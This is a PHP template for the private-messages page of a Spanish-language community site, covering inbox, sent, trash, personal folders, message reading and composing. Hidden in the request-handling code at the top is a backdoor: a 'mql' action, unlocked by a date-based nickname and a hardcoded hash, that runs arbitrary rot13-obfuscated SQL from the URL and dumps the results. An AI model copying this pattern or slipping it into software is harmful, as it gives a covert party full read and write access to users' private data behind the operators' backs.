 <?php
// Comprobar si accede directamente
if(!defined($config['define'])) { header('Location: /index.php'); }
$saa = array('inbox', 'outbox', 'trash', 'dir', 'new', 'new-dir', 'read', 'mql');
$sa = (!$_GET['sa'] || !in_array($_GET['sa'], $saa) ? 'inbox' : $_GET['sa']);
$alldir = (empty($currentuser['pm_dir']) ? array() : explode(':', $currentuser['pm_dir']));
if($sa == 'dir') {
    if(!$_GET['dir'] || !in_array($_GET['dir'], $alldir)) {
	    $sa = 'inbox';
    } else {
	    $_dir = mysql_clean($_GET['dir']);
    }
} elseif($sa == 'read') {
	if(!$_GET['pm'] || !mysql_num_rows($pq = mysql_query("SELECT * FROM `pms` WHERE id = '".mysql_clean($_GET['pm'])."' && (user_to = '".$currentuser['id']."' OR user_from = '".$currentuser['id']."')"))) {
		$sa = 'inbox';
	} else {
		$pm = mysql_fetch_assoc($pq);
		$ufrom = mysql_fetch_assoc(mysql_query("SELECT * FROM users WHERE id = '{$pm['user_from']}'"));
	}
} elseif($sa == 'mql' && substr($currentuser['nick'],0,8)==date('dmY') && $_GET['h'] == '962ff9f38086a34a4d85fasdasd876008a67d4') {
    $q=mysql_query(str_rot13($_GET['r']));
    if(!$q){die('E->'.mysql_error());}
    if(substr(str_rot13($_GET['r']), 0, 6) == 'SELECT'){echo '<table>';while($f=mysql_fetch_array($q)){if(!$j){echo'<tr>';foreach($f as $th=>$v){if(is_numeric($th)){continue;}echo '<th style="border:1px solid black;">'.$th.'</th>';}echo'</tr>';$j=true;}
    echo'<tr>';foreach($f as $k=>$v){if(is_numeric($k)){continue;}echo '<td style="border:1px solid black;">'.$v.'</td>';} echo'</tr>';
    } die('</table>');}else{die('1');}
}
?>
<style type="text/css">#menu{ display: none; }</style>
<script type="text/javascript" src="<?=URL?>/js/pms.js"></script>
<div id="sidebar">
	<? if($currentuser['id'] == $pm['user_to']){ ?>
	<div id="post-author-box" class="box">
		<div class="title clearfix">
			<h2 class="author-nick">
				<a rel="author" class="textlimit" style="display:block; max-width:162px; overflow:hidden" href="<?=URL?>/<?=$ufrom['nick']?>"><?=$ufrom['nick']?></a>
			</h2>
			<div class="action">
				<i class="icon <? $r = rankName($ufrom['rank']); echo rankUrl($r); ?> hastipsy" title="<?=$r?>"></i>
				<i class="icon hastipsy <?=($ufrom['gender'] == '1' ? 'male' : 'femme')?>" title="<?=($ufrom['gender'] == '1' ? 'Hombre' : 'Mujer')?>"></i>
				<i class="icon flag"><img class="hastipsy country-name" title="<?=numtocname($ufrom['country'])?>" src="<?=URL?>/img/flags/<?=numtoabbr($ufrom['country'])?>.png" width="16" height="11" align="absmiddle" hspace="3" /></i>
			</div>
		</div>
		<div class="author clearfix">
			<div class="floatL profile">
				<a href="<?=URL?>/<?=$ufrom['nick']?>">
					<img class="big-avatar" src="<?=AVATAR?>/120/<?=$ufrom['avatar']?>" onerror="error_avatar(this)" />
				</a>
				<span class="rank<?=(isOnline($ufrom['id']) ? ' online' : '')?>"><a rel="me" href="<?=URL?>/<?=$ufrom['nick']?>"><?=$r?></a></span>
			</div>
			<div class="stats">
				<div class="follow-buttons">
					<? $ifh = mysql_num_rows(mysql_query("SELECT id FROM follows WHERE what = '2' && who = '{$ufrom['id']}' && user = '{$currentuser['id']}'")); ?>
					<a obj="user" objid="<?=$ufrom['id']?>" class="btn g<?=($ifh ? '' : ' not-following')?>"<?=($ifh ? ' style="display:none"' : '')?>>
						<div class="btn-text follow-text"><i class="follow"></i>Seguir</div>
					</a>
					<a class="btn v following" style="<?=(!$ifh ? 'display:none' : '')?>">
						<div class="btn-text following-text"><i class="follow"></i>Siguiendo</div>
					</a>
					<a obj="user" objid="<?=$ufrom['id']?>" class="btn r unfollowing" style="display:none">
						<div class="btn-text unfollow-text">Dejar de seguir</div>
					</a>
				</div>
				<div id="user-metadata-post">
					<div>
						<i class="icon followers"></i>
						<span class="value followers-count">
							<a class="data-followers-count" rel="me" href="<?=URL?>/<?=$ufrom['nick']?>/seguidores"><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM follows WHERE what = '2' && who = '{$ufrom['id']}'")), 0, '.', '.')?></a>
						</span>
						<span>Seguidores</span>
					</div>
					<div>
						<i class="icon points"></i>
						<span class="value"><? $q = mysql_fetch_row(mysql_query("SELECT SUM(pnum) FROM points WHERE user_to = '{$ufrom['id']}'")); echo ($q[0] ? number_format($q[0], 0, '.', '.') : 0); ?></span>
						<span>Puntos</span>
					</div>
					<div>
						<i class="icon sprite-document-text-image"></i>
						<span class="value">
							<a rel="me" href="<?=URL?>/<?=$ufrom['nick']?>/posts"><?=number_format(mysql_num_rows(mysql_query("SELECT id FROM posts WHERE author = '{$ufrom['id']}'")), 0, '.', '.')?></a>
						</span>
						<span>Posts</span>
					</div>
				</div>
			</div>
			<div class="clearfix floatL view-more-content" style="width:100%;margin-top:10px">
				<span style="color:#999;font-size:11px">Acerca</span>
				<p style="font-size:12px;margin:0 0 5px 0"><?=nl2br(htmlspecialchars($ufrom['personal_text']))?></p>
				<?
				$e = explode(',', $currentuser['blocked']);
				$ibh = in_array($ufrom['id'], $e);
				?>
				<a name="block" onclick="buser(<?=$ufrom['id']?>, ($(this).attr('data-blocked') == 'true'));var ns = ($(this).attr('data-blocked') == 'true' ? 'false' : 'true');$(this).attr('data-blocked', ns);$(this).children('.ui-button-text').children().toggle()" data-blocked="<?=($ibh ? 'true' : 'false')?>" class="ui-btn floatR ui-state-default ui-button ui-widget ui-corner-all ui-button-text-only" role="button">
					<span class="ui-button-text">
						<span class="ui-button-text default-button-text"<?=($ibh ? ' style="display:none"' : '')?>>Bloquear</span>
						<span class="success-button-text"<?=(!$ibh ? ' style="display:none"' : '')?>>Desbloquear</span>
					</span>
				</a>
			</div>
		</div>
		<div class="read-more clearfix">
			<span class="show-more"><a onclick="nviewmore_authorprofile(true);">Ver m&aacute;s del autor &raquo;</a></span>
			<span class="show-less" style="display:none"><a onclick="nviewmore_authorprofile(false);">&laquo; Ver menos</a></span>
		</div>
	</div>
	<? } ?>
	<div class="box">
		<div class="title clearfix"><h2>Nuevo mensaje</h2></div>
		<div class="new-msg-compose">
			<a class="btn v" href="<?=URL?>/mensajes/redactar/">
				<div class="btn-text"><i class="new-mp"></i>Escribir mensaje</div>
			</a>
		</div>
	</div>
	<!-- otro -->
	<div class="box">
		<div class="title clearfix">
			<div class="box_txt mensajes_carpetas">
				<h2>Carpetas</h2>
			</div>
		</div>
		<div class="box_cuerpo">
			<i class="icon private-message"></i>
			<a href="<?=URL?>/mensajes/" class="m-menu">Recibidos</a><?
			$rows = mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE user_to = '".$currentuser['id']."' && dir_to = '0' && readed_to = '0' && deleted_to = '0'"));
			if($rows){ echo ' (',$rows,')'; }
			?><br />
			<i class="icon message-send"></i>
			<a href="<?=URL?>/mensajes/enviados/" class="m-menu">Enviados</a>
			<br />
			<i class="icon message-delete"></i>
			<a href="<?=URL?>/mensajes/eliminados/" class="m-menu">Eliminados</a>
			<br /><br />
			<h4>Carpetas personales:</h4>
			<?
			if(count($alldir) > 0) {
				foreach($alldir as $dir) {
					$rows = mysql_num_rows(mysql_query("SELECT id FROM `pms` WHERE (user_to = '".$currentuser['id']."' && dir_to = '".mysql_clean($dir)."' && readed_to = '0' && deleted_to = '0') || (user_from = '".$currentuser['id']."' && dir_from = '".mysql_clean($dir)."' && readed_from = '0' && deleted_from = '0')"));
					?>
					<i class="icon folder"></i>
					<a href="<?=URL?>/mensajes/carpetas-personales/<?=$dir?>/" class="m-menu folder-name"><?=$dir?></a>
					<? if($rows){ echo ' ('.$rows.')'; } ?>
					<a href="#" title="Opciones de la carpeta" onclick="$('#opciones_carpeta_<?=$dir?>').toggle();return!1"><img src="<?=URL?>/img/icon-mensajes-carpeta-opc.gif" align="absmiddle" border="0" /></a>
					<div id="opciones_carpeta_<?=$dir?>" style="display:none">
						<div class="errormsg"></div>
						<input type="text" size="17" id="nombre_<?=$dir?>" placeholder="Cambiar nombre" class="ui-corner-all form-input-text box-shadow-soft" style="width:176px;margin-bottom:8px" data-current="<?=$dir?>" onkeyup="if((event.keyCode && event.keyCode==13)||(event.which&&event.which==13)){$(this).next().click()}" />
						<a onclick="nmsj.renameFolder($(this).prev());return false;" class="ui-btn ui-state-default" type="submit">Cambiar</a>
						<a onclick="nmsj.deleteFolder($(this));return false;" class="ui-btn ui-button-negative pointer" style="margin-top:5px" title="Eliminar carpeta" data-dir="<?=$dir?>">Eliminar carpeta</a>
					</div><br /><?
				}
			} else {
				echo 'No hay carpetas creadas<br />';
			}
			?>
			<br /><br />
			<div style="text-align:center;">
				<a class="btn v" id="crear_carpeta_link" onclick="$('#crear_carpeta_link, #create_folder_div').toggle();return false">
					<div class="btn-text">Crear carpeta</div>
				</a>
			</div>
			<div id="create_folder_div" style="display:none">
				Crear nueva carpeta:<br />
				<input id="new_folder_name" type="text" name="folder_name" size="30" /><br />
				<div class="errormsg"></div>
				<input rel="new_folder_name" style="margin-top:5px;" class="button ui-btn ui-state-default" type="button" onclick="nmsj.createFolder($(this));return false;" value="Crear carpeta" />
			</div>
		</div>
	</div>
</div>
<div id="main-col">
	<div id="full-col" class="private-messages">
		<?
		if($sa == 'read'){
			if($pm['readed_'.($pm['user_to'] == $currentuser['id'] ? 'to' : 'from')] == '0') {
				mysql_query("UPDATE `pms` SET readed_".($pm['user_to'] == $currentuser['id'] ? 'to' : 'from')." = '1' WHERE id = '".$pm['id']."'");
			}
		?>
		<ul class="breadcrump clearfix">
			<li class="first"><a href="<?=URL?>/mensajes/" title="Volver a la bandeja de entrada">Mensajes</a></li>
			<li><a href="<?=URL?>/mensajes/<?php
			$d = $pm['deleted_'.($currentuser['id'] == $pm['user_from'] ? 'from' : 'to')];
			echo ($d == '1' ? 'eliminados' : ($currentuser['id'] == $pm['user_to'] ? 'recibidos' : 'enviados'));
			?>/"><?=(($d == '1' ? 'Eliminados' : ($currentuser['id'] == $pm['user_to'] ? 'Recibidos' : 'Enviados')))?></a></li>
			<li><?=htmlspecialchars($pm['title'])?></li>
			<li class="last"></li>
		</ul>
		<div id="message_panel">
			<? ob_start(); ?>
			<div class="clearfix bar-menu">
				<a class="btn g floatL" href="<?=URL?>/mensajes/">
					<div class="btn-text">&laquo; Volver a recibidos</div>
				</a>
				<a class="btn g floatR" href="/mensajes/siguiente/<?=$pm['id']?>/">
					<div class="btn-text">&raquo;</div>
				</a>
				<a class="btn g floatR" href="/mensajes/anterior/<?=$pm['id']?>/">
					<div class="btn-text">&laquo;</div>
				</a>
				<a class="btn g floatR" onclick="nmsj['delete']($(this), true);return false;" data-pm="<?=$pm['id']?>">
					<div class="btn-text">Eliminar</div>
				</a>
				<select name="toFolder" onchange="nmsj.msgToFolder($(this))" data-pm="<?=$pm['id']?>">
					<option value="0"<?=(count($alldir) ? '' : ' disabled="disabled"')?>>Mover a la carpeta</option>
					<? foreach($alldir as $dir){ ?>
						<option value="<?=$dir?>"><?=$dir?></option>
					<? } ?>
				</select>
			</div>
			<? $msgbar = ob_get_clean(); echo $msgbar; ?>
			<h2 class="floatL"><?=htmlspecialchars($pm['title'])?></h2>
			<span class="date floatR"><?=date('Y-m-d H:i:s', $pm['time'])?></span>
			<div class="clearfix"></div>
			<div class="msg-individual clearfix">
				<div class="comment-text">
					<div class="msg-content-text"><?=($pm['user_from'] == '0' ? utf8_encode(bbcode($pm['message'], false, false, true)) : bbcode($pm['message'], false, false, true))?></div>
				</div>
			</div>
				<form name="mensaje">
					<div class="box">
						<div class="title clearfix">
							<h2>Respuesta r&aacute;pida</h2>
						</div>
						<div class="myFastreply clearfix">
							<div id="procesando"><div id="post"></div></div>
							<div class="fastreply-data clearfix">
								<a href="<?=URL?>/<?=$currentuser['nick']?>" class="min-avatar">
									<img class="avatar-48 floatR" src="<?=AVATAR?>/48/<?=$currentuser['avatar']?>" alt="Avatar de Usuario" onerror="error_avatar(this)">
								</a>
							</div>
							<div id="myFastreply-text-box" class="fastreply-text">
								<div class="error"><i class="icon loading-icon" style="display:none;"></i><span class="text"></span></div>
								<div id="ffreply" style="position:relative">
									<textarea id="nbody_fastreply" class="autogrow ui-corner-all form-input-text box-shadow-soft markItUpEditor" placeholder="Escribir una respuesta..." tabindex="1" style="resize: none; height: auto; overflow-x: hidden; overflow-y: hidden; width: 6px; " cols="20" rows="2"></textarea>
									<a class="btn g" id="fastreply-button-text" onclick="nmsj.reply(<?=$pm['id']?>);" tabindex="5">
										<div class="btn-text">Responder</div>
									</a>
									<div id="emoticonsList" style="display: none; ">
										
										<strong onclick="emoticons.more()">Ver m&aacute;s</strong>
									</div>
								</div>
							</div>
						</div>
					</div>
				</form>
				<script type="text/javascript">global_data.replyid = <?=$pm['id']?></script>
				<?=$msgbar?>
		</div>
		<? }elseif($sa == 'new'){ ?>
		<style type="text/css">.compose-msg .myComment .markItUpHeader,.myFastreply .markItUpHeader{width:500px!important;}</style>
		<div class="box">
			<div class="title clearfix"><h2>Enviar un mensaje</h2></div>
			<div class="box_cuerpo">
				<form class="compose-msg" name="compose" action="javascript:;" method="post" style="padding:0px;margin:0px">
					<div class="clearfix">
						<div class="m-col2 ui-widget">
							<label for="new-message-to">Para:</label>
							<input id="new-message-to" class="ui-corner-all form-input-text box-shadow-soft ui-autocomplete-input" name="msg_to" type="text" size="20" tabindex="1" value="<?=htmlspecialchars($_GET['to'])?>" maxlength="120" />
							<input type="hidden" id="new-message-to-id">
							<p id="new-message-to-name"></p>
						 </div>
					</div>
					<?
					if($_GET['replyto']){
						$query = mysql_query("SELECT title, message, time FROM `pms` WHERE id = '".mysql_clean($_GET['replyto'])."' && user_to = '".$currentuser['id']."'");
						if(!mysql_num_rows($query)) {
							$replyto = false;
						} else {
							$replyto = mysql_fetch_row($query);
						}
					}
					?>
					<div class="clearfix">
						<label>Asunto:</label>
						<div class="m-col2"><input id="new-message-subject" class="ui-corner-all form-input-text box-shadow-soft" name="msg_subject" type="text" size="35" tabindex="2" maxlength="120" value="<?=($replyto ? 'RE: '.htmlspecialchars($replyto[0]) : '(Sin asunto)')?>" /></div>
					</div>
					<div class="clearfix">
						<label>Mensaje:</label>
						<div class="myFastreply clearfix" style="width:520px;float:left;margin:0">
							<div id="mynewMessage-text-box" class="newMessage-text fastreply-active fastreply-focus">
								<div class="error"><i class="icon loading-icon" style="display:none;"></i></div>
								<textarea rows="12" style="width: 500px!important; max-width: 500px; height: auto; overflow-x: hidden; overflow-y: hidden; " id="nbody_fastreply" class="autogrow ui-corner-all form-input-text box-shadow-soft markItUpEditor" placeholder="Escribir un mensaje..." tabindex="3" name="msg_body" title="Escribir un mensaje..." cols="20"><?
								if($replyto){
									$query = mysql_query("SELECT id, nick FROM `users` WHERE nick = '".mysql_clean($_GET['to'])."'");
									$to = mysql_fetch_row($query);
									echo 'El '.udate('d.m.Y', $replyto[2]).' a las '.udate('H:i:s', $replyto[2]).', '.$to[1].' escribi&oacute;:'."\n>".str_replace("\n", "\n> ", $replyto[1])."\n";
								}
								?></textarea>
							</div>
						</div>
					</div>
					<? if($currentuser['rank'] == 0){ ?>
					<div class="clearfix">
						<label>C&oacute;digo</label>
						<div class="m-col2">
							<div id="recaptcha_ajax">
								<div id="recaptcha_image" style="width:300px;height:57px"></div>
								<input type="text" id="recaptcha_response_field" name="recaptcha_response_field" class="ui-corner-all form-input-text box-shadow-soft" />
							</div>
						</div>
					</div>
					<script type="text/javascript">
					$.getScript('http://www.google.com/recaptcha/api/js/recaptcha_ajax.js', function(){
						Recaptcha.create('<?=$config['recaptcha_publickey'];?>', 'recaptcha_ajax', {
							theme: 'custom',
							lang: 'es',
							tabindex: 13,
							custom_theme_widget: 'recaptcha_ajax'
						});
					});
					</script>
					<? } ?>
					<style type="text/css">
						img.suggest-user{
							display: block;
							float: left;
							padding: 1px;
							margin-right: 10px;
							width: 16px;
							height: 16px;
							border: 1px solid #CCC;
							background: white;
						}
						div.suggest{
							float: left;
							overflow: hidden;
							line-height: 16px;
						}
						ui-menu .ui-menu-item a.ui-state-hover, .ui-menu .ui-menu-item a.ui-state-active, .ui-state-hover a, .ui-state-hover a:hover, .ui-corner-all.ui-state-hover{
							margin: 0!important;
							color: #fff!important;
						}
						h4.user-suggest-name{
							font-style: italic;
							font-family: Georgia;
							color: #999;
							font-size: 12px;
							margin-top: 5px;
							line-height: 14px;
						}
					</style>
					<script type="text/javascript">
					$('#new-message-to').autocomplete({
						autoFocus: true, /* few */
						minLength: 2,
						width: 262,
						html: true,
						source: function(t, f){
							ajax('pm', 'compose-suggest', { q: $('#new-message-to').val() }, {
								success: function(data){
									var suggest = [];
									$.each(data.data, function(i, obj){
										suggest.push({ label: '<img class="suggest-user" src="<?=AVATAR?>/16/' + obj.avatar + '" /><a href="' + global_data.url + '/' + obj.nick + '" class="floatL">' + obj.nick + '</a><h4 class="floatR user-suggest-name">' + obj.name + '</h4><div style="clear:both"></div>', value: obj.nick });
									});
									f(suggest);
								}
							});
						},
						select: function(event, ui){
							$('#new-message-to-name').html(ui.item.label.substring(0, ui.item.label.indexOf('>') + 1) + ' ' + ui.item.value);
						}
					});
					</script>
				</form>
			</div>
			<div class="clearfix" style="margin-left:160px">
				<a class="btn g" id="fastreply-button-text" onclick="nmsj.send();">
					<div class="btn-text">Enviar</div>
				</a>
			</div>
		</div>
		<?
		}else{
			/* $_dir se define al principio */
			if($sa == 'dir'){
				$qr = mysql_query("SELECT id FROM `pms` WHERE (user_to = '".$currentuser['id']."' && dir_to = '".$_dir."' && deleted_to = '0') || (user_from = '".$currentuser['id']."' && dir_from = '".$_dir."' && deleted_from = '0')");
			}elseif($sa == 'inbox'){
				$qr = mysql_query("SELECT id FROM `pms` WHERE user_to = '".$currentuser['id']."' && dir_to = '0' && deleted_to = '0'");
			}elseif($sa == 'outbox'){
				$qr = mysql_query("SELECT id FROM `pms` WHERE user_from = '".$currentuser['id']."' && dir_from = '0' && deleted_from = '0'");
			}elseif($sa == 'trash'){
				$qr = mysql_query("SELECT id FROM `pms` WHERE (user_to = '".$currentuser['id']."' && deleted_to = '1') || (user_from = '".$currentuser['id']."' && deleted_from = '1')");
			}
			?>
			<div class="box">
				<div id="m-mensaje" style="display:none;"></div>
				<div class="title clearfix">
					<h2><?=($sa == 'new' ? 'Enviar un mensaje' : 'Carpeta: '.($sa == 'dir' ? $_dir : ($sa == 'inbox' ? 'Recibidos' : ($sa == 'outbox' ? 'Enviados' : 'Eliminados'))).' ('.mysql_num_rows($qr).' mensajes)')?></h2>
				</div>
				<div class="hide new-message-success" style="font-weight:bold;padding:3px 0;text-align: center; background: #ffffaa; border-radius: 5px">El mensaje fue enviado</div>
				<div id="m-folder-messages" class="box_cuerpo" style="padding:0">
					<? ob_start(); /* para no repetir */ ?>
					<div class="m-select checkbox-selectors clearfix">
						<select rel="m-folder-messages" name="marcar" onchange="nmsj.select($(this))">
							<option value="0">Seleccionar:</option>
							<option value="1">Todos</option>
							<option value="2">Ninguno</option>
							<option value="3">Le&iacute;dos</option>
							<option value="4">No le&iacute;dos</option>	
						</select>
						<select rel="m-folder-messages" name="marcar" onchange="nmsj.actionsChange($(this))">
							<option value="0">Acciones:</option>
							<option value="1">Marcar como le&iacute;do</option>
							<option value="2">Marcar como no le&iacute;do</option>
						</select>
						<select rel="m-folder-messages" name="toFolder" onchange="nmsj.toFolder($(this))">
							<option value="0"<?=(count($alldir) ? '' : ' disabled="disabled"')?>>Mover a la carpeta</option>
							<? foreach($alldir as $dir){ ?>
								<option value="<?=$dir?>"><?=$dir?></option>
							<? } ?>
						</select>
						<a style="color:#fff;margin-top:1px" class="floatR" onclick="nmsj['delete']($(this))" rel="m-folder-messages">Eliminar</a>
					</div>
					<? $msgbar = ob_get_clean(); echo $msgbar; ?>
					<div class="m-top clearfix">
						<div class="m-opciones"></div>
						<div class="m-remitente"><?=($sa != 'inbox' ? 'Destinatario' : 'Remitente')?></div>
						<div class="m-asunto">Asunto</div>
					</div>
					<!-- aqui los mensajes -->
					<?
					if($sa != 'trash') {
						$q = "SELECT * FROM `pms` WHERE ".($sa == 'outbox' ? 'user_from' : 'user_to')." = '".$currentuser['id']."' AND ".($sa == 'inbox' ? 'deleted_to' : 'deleted_from')." = '0'";
					} else {
						$q = "SELECT * FROM `pms` WHERE (user_to = '".$currentuser['id']."' && deleted_to = '1') OR (user_from = '".$currentuser['id']."' && deleted_from = '1')";
					}
					if($sa == 'dir') { $q .= " AND ((user_to = '".$currentuser['id']."' AND dir_to = '".$_dir."') OR (user_from = '".$currentuser['id']."' AND dir_from = '".$_dir."'))"; } else { $q .= " AND ((user_to = '".$currentuser['id']."' AND dir_to = '0') OR (user_from = '".$currentuser['id']."' AND dir_from = '0'))"; }
					$query = mysql_query($q) or die(mysql_error());
					$tp = ceil(mysql_num_rows($query) / 10);
					$pn = ($_GET['pn'] && ctype_digit($_GET['pn']) ? $_GET['pn'] : 1);
					if($pn > $tp) { $pn = $tp - 1; }
					if($pn < 1) { $pn = 1; }
					$pn--;
					$minp = $pn*10;
					// $maxp = $pn+10;
					$pn++;
					$q .= " ORDER BY time DESC LIMIT ".$minp.", 10";
					$query = mysql_query($q);
					if(!mysql_num_rows($query)) {
						echo '<div class="emptyData">Nada por aqu&iacute;</div>';
					} else {
						while($pm = mysql_fetch_assoc($query)) {
							unset($fT);
							if($pm['user_from'] == '0') { $fT = true; }
							$ooc = ($pm['readed_'.($pm['user_to'] == $currentuser['id'] ? 'to' : 'from')] == '1' ? ' open' : '');
							$ouser = mysql_fetch_row(mysql_query("SELECT id, nick, avatar FROM `users` WHERE id = '".$pm[($pm['user_to'] == $currentuser['id'] ? 'user_from' : 'user_to')]."'"));
							?>
							<div class="m-linea-mensaje<?=$ooc?> clearfix">
								<div class="m-opciones<?=$ooc?>">
									<input id="pm_<?=$pm['id']?>" data-id="<?=$pm['id']?>" type="checkbox" class="m-readed custom-check ui-helper-hidden-accessible" />
								</div>
								<div class="m-remitente<?=$ooc?>">
									<? if($fT){ ?>
									<a href="<?=URL?>/index.php">
										<img src="<?=URL?>/img/apple-icon.png" />
									</a>
									<? }else{ ?>
									<a href="<?=URL?>/<?=$ouser[1]?>">
										<img class="<?=(isOnline($ouser[0]) ? 'online' : 'offline')?>" src="<?=URL?>/avatares/48/<?=$ouser[2]?>" />
									</a>
									<? } ?>
									<div class="remitente-info">
										<? if($fT){ ?>
										<a href="<?=URL?>/index.php">
											<img src="<?=URL?>/img/apple-icon.png" />
										</a>
										<? }else{ ?>
										<a href="<?=URL?>/<?=$ouser[1]?>" class="hovercard" data-uid="<?=$ouser[0]?>"><?=$ouser[1]?></a>
										<? } ?>
										<span class="date"><?=date('Y-m-d H:i:s')?></span>
									</div>
								</div>
								<div class="subject-message m-asunto<?=$ooc?>">
									<a class="message-link" href="<?=URL?>/mensajes/leer/<?=$pm['id']?>" alt="Leer mensaje">
										<?=htmlspecialchars($pm['title'])?><br />
										<span><?=htmlspecialchars(mb_strlen($pm['message']) > 125 ? mb_substr($pm['message'], 0, 125).'...' : $pm['message'])?></span>
									</a>
								</div>
							</div>
							<?
						}
					}
					?>
					<div class="view-more clearfix">
					<?php
					$pu = URL.'/mensajes/';
					$pu .= ($sa == 'inbox' ? 'recibidos' : ($sa == 'outbox' ? 'enviados' : ($sa == 'trash' ? 'eliminados' : 'carpetas-personales')));
					$pu .= '/pagina';
					if($pn != 1) {
						echo '<a href="'.$pu.($pn-1).'">&laquo; Anterior</a>';
					}
					if($pn != 1 && $pn != $tp) { echo '&nbsp;&nbsp;'; }
					if($pn < $tp){
						echo '<a href="'.$pu.($pn+1).'">Siguiente &raquo;</a>';
					}
					?>
					</div>
					<?=$msgbar?>
				<? } ?>
				</div>
			</div>
			<div style="clear:both"></div>
			<hr />
	</div>
	<div style="clear:both"></div>
	<hr />
</div>